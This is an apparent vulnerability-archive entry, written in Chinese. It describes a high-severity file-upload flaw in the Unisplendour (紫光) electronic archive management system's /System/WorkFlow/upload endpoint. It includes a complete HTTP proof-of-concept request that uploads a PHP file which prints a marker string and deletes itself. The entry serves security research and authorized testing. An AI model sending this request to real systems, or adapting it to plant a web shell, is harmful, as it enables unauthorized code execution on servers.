---
title: 紫光电子档案管理系统 /System/WorkFlow/upload 文件上传漏洞
cve: ''
severity: 高危
type: 文件上传,HW-2024
vendor: 紫光
product: 紫光电子档案管理系统
published: '2024-10-25'
poc: Public
language: http
source: https://gobysec.net/updates#Ziguang
biupoc_url: https://poc.biu.life/ti/YLG0AULH__7NtGvP8vicdUM8IrQfYw1YEMQW6fYdmqqf9Ed44_7dcm616UEuRHUzLIKMAGtJaHXp9Rg1f2OmffAvEbXz9aycRJkfF4swacv1H7Gc8PUjSIpRVFnvV1uz_qd30A
references: []
---

# 紫光电子档案管理系统 /System/WorkFlow/upload 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YLG0AULH__7NtGvP8vicdUM8IrQfYw1YEMQW6fYdmqqf9Ed44_7dcm616UEuRHUzLIKMAGtJaHXp9Rg1f2OmffAvEbXz9aycRJkfF4swacv1H7Gc8PUjSIpRVFnvV1uz_qd30A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件上传,HW-2024
- **影响产品**：紫光电子档案管理系统
- **收录日期**：2024-10-25
- **PoC 状态**：Public

## 描述

紫光软件系统有限公司是紫光股份有限公司的控股子公司，紫光股份有限公司是主营IT和通讯业务的A股上市公司，是国家520户重点企业、国家重点高新技术企业、国家863计划成果产业化基地、全国电子信息“百强”企业。曾荣获国家技术发明奖、北京市名牌产品等数十项奖励。

## PoC

```http
POST /System/WorkFlow/upload.html?token=5117e82385cef4c12547fdd4c028b97a1-1 HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip, deflate
Connection: keep-alive
Content-Length: 566
Content-Type: multipart/form-data; boundary=vow8ojiofbpypwih3t3i
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

--vow8ojiofbpypwih3t3i
Content-Disposition: form-data; name="userID"

admin
--vow8ojiofbpypwih3t3i
Content-Disposition: form-data; name="fondsid"

1
--vow8ojiofbpypwih3t3i
Content-Disposition: form-data; name="comid"

1
--vow8ojiofbpypwih3t3i
Content-Disposition: form-data; name="token"

affe447f075bac53a7e568e833391e67
--vow8ojiofbpypwih3t3i
Content-Disposition: form-data; name="Filedata"; filename="wizjbifuta.php"
Content-Type: multipart/form-data


<?php echo "2ccASC47CJ474cqTBuzA0q6FCAS";unlink(__FILE__); ?>
--vow8ojiofbpypwih3t3i--
```

独立文件：[`pocs/2024/2024_紫光电子档案管理系统-system-workflow-upload-文件上传漏洞.http`](../../pocs/2024/2024_紫光电子档案管理系统-system-workflow-upload-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Ziguang
- 无
